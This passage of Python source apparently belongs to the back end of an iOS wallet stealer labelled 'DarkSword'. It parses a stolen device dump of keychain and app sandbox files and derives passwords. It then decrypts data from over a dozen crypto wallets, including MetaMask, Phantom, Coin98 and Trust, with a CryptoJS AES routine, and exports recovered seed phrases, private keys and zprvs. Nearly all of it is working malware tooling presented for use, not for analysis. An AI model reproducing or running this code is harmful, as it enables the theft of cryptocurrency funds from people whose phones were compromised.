    passwords = list(dict.fromkeys(d["password"] for d in derived_passwords))
    attempts = []
    for path, b64 in sandbox.items():
        if not path.endswith(".json") and "manifest" in path:
            continue
        try:
            arr = json.loads(base64.b64decode(b64))
        except Exception:
            continue
        if not isinstance(arr, list):
            continue
        for w in arr:
            enc = w.get("mnemonic", "")
            if not enc.startswith("U2F"):
                continue
            for pwd in passwords:
                plain = cryptojs_aes_decrypt_encrypted_b64(enc, pwd)
                attempts.append({"file": path, "password_source": pwd, "ok": bool(plain)})
                if plain and re.match(r"^[a-z]+( [a-z]+){11,23}$", plain):
                    results["coin98"].setdefault("sandbox_decrypted", []).append({
                        "file": path,
                        "name": w.get("name"),
                        "address": w.get("address"),
                        "password_source": pwd,
                        "mnemonic": plain,
                    })
    if attempts and not results["coin98"].get("sandbox_decrypted"):
        results["coin98"]["sandbox_cryptojs_attempts"] = len(attempts)
        results["coin98"]["sandbox_note"] = "keychain plaintext already extracted; sandbox CryptoJS layer not unlocked by derived passwords"


def cryptojs_aes_decrypt_encrypted_b64(b64_str, password):
    try:
        raw = base64.b64decode(b64_str)
        if raw[:8] != b"Salted__":
            return None
        salt = raw[8:16]
        ct = raw[16:]
        derived = b""
        prev = b""
        while len(derived) < 48:
            prev = hashlib.md5(prev + password.encode() + salt).digest()
            derived += prev
        key, iv = derived[:32], derived[32:48]
        pt = AES.new(key, AES.MODE_CBC, iv).decrypt(ct)
        pad = pt[-1]
        if 1 <= pad <= 16 and pt[-pad:] == bytes([pad] * pad):
            text = pt[:-pad].decode("utf-8", errors="replace")
            return text
    except Exception:
        pass
    return None


def process_global_wallet(data, results):
    items = items_for_wallet(data, "global_wallet")
    out = {
        "keychain_items": len(items),
        "bundle_id": "com.global.wallet.ios",
        "status": "partial",
        "method": "keychain_extract",
        "reason": "Global Wallet app installed; only device/analytics keychain entries in export (no seed/mnemonic)",
    }
    results["global_wallet"] = out


def ensure_all_wallets(results, wallet_apps):
    for w in wallet_apps:
        if w not in results:
            results[w] = {"status": "missing", "reason": "not processed"}


def _dedupe_field(items, field):
    """Keep unique values for field; each item is {field: value}."""
    seen = set()
    out = []
    for item in items:
        val = item.get(field)
        if not val or val in seen:
            continue
        seen.add(val)
        out.append({field: val})
    return out


def _collect_secrets(wallet_name, raw):
    """Gather mnemonic / privateKey / zprv from heterogeneous processor output."""
    mnemonics, private_keys, zprvs = [], [], []

    def add_mnemonic(m):
        if m:
            mnemonics.append({"mnemonic": m})

    def add_private_key(k):
        if k:
            private_keys.append({"privateKey": k})

    def add_zprv(z):
        if z:
            zprvs.append({"zprv": z})

    if raw is None:
        pass
    elif isinstance(raw, list):
        for item in raw:
            if item.get("mnemonic"):
                add_mnemonic(item["mnemonic"])
    elif isinstance(raw, dict):
        if raw.get("mnemonic"):
            add_mnemonic(raw["mnemonic"])

        for w in raw.get("wallets", []):
            if w.get("mnemonic"):
                add_mnemonic(w["mnemonic"])
            if w.get("privateKey"):
                add_private_key(w["privateKey"])

        for w in raw.get("unique_mnemonics", []):
            if w.get("mnemonic"):
                add_mnemonic(w["mnemonic"])
            if w.get("privateKey"):
                add_private_key(w["privateKey"])

        for w in raw.get("mnemonics", []):
            if isinstance(w, str):
                add_mnemonic(w)
            elif w.get("mnemonic"):
                add_mnemonic(w["mnemonic"])

        for w in raw.get("private_keys", []) + raw.get("privateKeys", []):
            if w.get("privateKey"):
                add_private_key(w["privateKey"])
            if w.get("zprv"):
                add_zprv(w["zprv"])

        for w in raw.get("zprvs", []):
            if isinstance(w, str):
                add_zprv(w)
            elif w.get("zprv"):
                add_zprv(w["zprv"])

        for w in raw.get("sandbox_decrypted", []):
            if w.get("mnemonic"):
                add_mnemonic(w["mnemonic"])

    return (
        _dedupe_field(mnemonics, "mnemonic"),
        _dedupe_field(private_keys, "privateKey"),
        _dedupe_field(zprvs, "zprv"),
    )


def format_export(raw_results, wallet_apps):
    """
    统一导出格式（仅成功解密的 wallet）:
      mnemonics  -> [{mnemonic}]
      privateKeys -> [{privateKey}]
      zprvs      -> [{zprv}]
    重复值只保留一条；无数据的字段/失败的钱包均不输出。
    """
    out = {}

    for name in wallet_apps:
        raw = raw_results.get(name)
        mnemonics, private_keys, zprvs = _collect_secrets(name, raw)
        if not (mnemonics or private_keys or zprvs):
            continue
        entry = {}
        if mnemonics:
            entry["mnemonics"] = mnemonics
        if private_keys:
            entry["privateKeys"] = private_keys
        if zprvs:
            entry["zprvs"] = zprvs
        out[name] = entry

    return out


def _decrypt_step(label: str, fn, *args) -> None:
    try:
        fn(*args)
    except Exception as e:
        import sys

        print(f"[decrypt_war] skip {label}: {e}", file=sys.stderr)


def decrypt_payload(data):
    """Return export dict: {wallet: {mnemonics, privateKeys, zprvs}}."""
    derived_passwords = derive_passwords(data)
    wallet_apps = discover_wallets(data)

    results = {}

    _decrypt_step("plaintext_keychain", extract_plaintext_keychain, data, results)
    _decrypt_step("phantom_entropy", extract_phantom_entropy, data, results)
    _decrypt_step("trust_utc_hash", decrypt_trust_utc_hash, data, results)
    _decrypt_step("bitpie", process_bitpie, data, results)

    _decrypt_step("solflare", process_solflare, data, results, derived_passwords)
    _decrypt_step("imtoken", process_imtoken, data, results, derived_passwords)
    _decrypt_step("metamask", process_metamask, data, results, derived_passwords)
    _decrypt_step("tonkeeper", process_tonkeeper, data, results, derived_passwords)
    _decrypt_step("bitget", process_bitget, data, results, derived_passwords)
    _decrypt_step("ronin_wallet", process_ronin_wallet, data, results, derived_passwords)
    _decrypt_step("coinbase_wallet", process_coinbase_wallet, data, results, derived_passwords)
    _decrypt_step("coin98_sandbox", process_coin98_sandbox, data, results, derived_passwords)

    _decrypt_step("tonhub", process_tonhub, data, results)
    _decrypt_step("okx", process_okx, data, results)
    _decrypt_step("mytonwallet", process_mytonwallet, data, results, derived_passwords)
    _decrypt_step("global_wallet", process_global_wallet, data, results)
    _decrypt_step("tronlink", process_tronlink, data, results)
    ensure_all_wallets(results, wallet_apps)

    return format_export(results, wallet_apps)


def main():
    import argparse
    import os
    import sys

    ap = argparse.ArgumentParser(description="Decrypt DarkSword war payload.bin")
    ap.add_argument("input", help="war payload.bin (JSON)")
    ap.add_argument("-o", "--output", help="output decrypted.json (file or directory)")
    args = ap.parse_args()

    input_path = args.input
    if not os.path.isfile(input_path):
        print(f"File not found: {input_path}", file=sys.stderr)
        sys.exit(1)

    with open(input_path, encoding="utf-8") as f:
        data = json.load(f)

    export = decrypt_payload(data)

    output = args.output or os.path.dirname(os.path.abspath(input_path))
    if os.path.isdir(output):
        output_path = os.path.join(output, "decrypted.json")
    elif output.endswith(".json"):
        output_path = output
        os.makedirs(os.path.dirname(output_path) or ".", exist_ok=True)
    else:
        os.makedirs(output, exist_ok=True)
        output_path = os.path.join(output, "decrypted.json")

    with open(output_path, "w", encoding="utf-8") as f:
        json.dump(export, f, indent=2, ensure_ascii=False)

    wallet_apps = discover_wallets(data)
    preclassified = sorted(data.get("keychain", {}).get("wallets", {}).keys())

    print(f"Saved: {output_path}")
    print(f"Discovered wallet apps: {len(wallet_apps)} (pe_worker pre-classified: {len(preclassified)})")
    for name in wallet_apps:
        if name in export:
            e = export[name]
            parts = []
            if e.get("mnemonics"):
                parts.append(f"{len(e['mnemonics'])} mnemonic(s)")
            if e.get("privateKeys"):
                parts.append(f"{len(e['privateKeys'])} privateKey(s)")
            if e.get("zprvs"):
                parts.append(f"{len(e['zprvs'])} zprv(s)")
            print(f"  {name}: OK ({', '.join(parts)})")
        else:
            print(f"  {name}: —")
    print(f"Exported: {len(export)} wallet(s) with secrets")


if __name__ == "__main__":
    main()
